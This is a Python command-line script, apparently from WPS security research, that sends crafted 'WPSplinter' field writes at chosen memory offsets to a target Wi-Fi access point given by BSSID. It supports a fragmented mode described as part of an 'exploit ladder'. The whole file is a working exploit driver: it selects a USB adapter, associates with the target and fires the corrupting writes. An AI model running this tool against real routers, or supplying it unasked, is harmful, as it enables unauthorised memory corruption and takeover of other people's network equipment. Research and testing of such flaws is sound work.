#!/usr/bin/env python3
"""Fire WPSplinter field writes at one target. Default: the 0x800 calibration write.

Non-MF by default: the same copy reaches 0x800, then the parser completes and resets
total_received/total_bytes, so the WPS session is left clean. Use --mf for the exploit
ladder's fragmented write (leaves the session mid-reassembly).

Usage:
    uv run python ../research/wpsplinter/probe_write.py 0c:b9:37:xx:xx:xx \
        --ssid 178FDF --channel 6 --write 0x800=00000000
"""
from __future__ import annotations

import argparse
import asyncio
import logging
import sys
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parent))
from wifit3_wpsplinter import fire  # noqa: E402

from wifit3.device.manager import wlan_ifaces  # noqa: E402
from wifit3.models import AccessPoint  # noqa: E402


def parse_writes(items: list[str]) -> dict[int, bytes]:
    writes: dict[int, bytes] = {}
    for item in items:
        off_text, _, value_text = item.partition("=")
        writes[int(off_text, 0)] = bytes.fromhex(value_text)
    return writes


async def run(args) -> int:
    ifaces = wlan_ifaces()
    if not ifaces:
        print("[-] no supported USB adapter present")
        return 1
    iface = ifaces[0]
    if args.card:
        match = [i for i in ifaces if args.card.lower() in f"{i.name} {i.description}".lower()]
        if not match:
            print(f"[-] no card matches {args.card!r}")
            return 1
        iface = match[0]

    writes = parse_writes(args.write or ["0x800=00000000"])
    print(f"[*] adapter: {iface.name} ({iface.description})")
    print(f"[*] target : {args.bssid}  ssid={args.ssid!r}  ch={args.channel}")
    print(f"[*] writes : {', '.join(f'0x{k:x}={v.hex()}' for k, v in writes.items())}")
    print(f"[*] mode   : {'MF (fragmented)' if args.mf else 'complete (non-MF, resets state)'}")

    try:
        if not await iface.connect():
            print("[-] adapter connect failed")
            return 1
    except Exception as exc:
        print(f"[-] adapter connect failed: {exc}")
        return 1

    ap = AccessPoint(bssid=args.bssid.lower(), ssid=args.ssid, channel=args.channel, wps=True)
    try:
        result = await asyncio.wait_for(
            fire(iface, ap, mode="write", writes=writes, write_mf=args.mf, wait=args.wait),
            timeout=args.wait + 30)
    except asyncio.TimeoutError:
        print("[-] write probe timed out")
        return 1
    except Exception as exc:
        logging.exception("write probe failed")
        print(f"[-] write probe failed: {exc}")
        return 1
    finally:
        try:
            await iface.close()
        except Exception:
            pass

    print(f"[=] assoc: {result.assoc}  eap_id: {result.eap_id}  frames_sent: {result.frames_sent}")
    print(f"[=] reply: {result.reply}")
    print(f"[=] writes: {result.extra.get('writes')}  mf={result.extra.get('mf')}")
    return 0


def main() -> int:
    parser = argparse.ArgumentParser(description=__doc__)
    parser.add_argument("bssid")
    parser.add_argument("--ssid", default="")
    parser.add_argument("--channel", type=int, default=6)
    parser.add_argument("--card", default="")
    parser.add_argument("--write", action="append", default=None)
    parser.add_argument("--mf", action="store_true")
    parser.add_argument("--wait", type=float, default=5.0)
    args = parser.parse_args()
    logging.basicConfig(level=logging.INFO, format="%(levelname)s %(name)s: %(message)s")
    return asyncio.run(run(args))


if __name__ == "__main__":
    raise SystemExit(main())
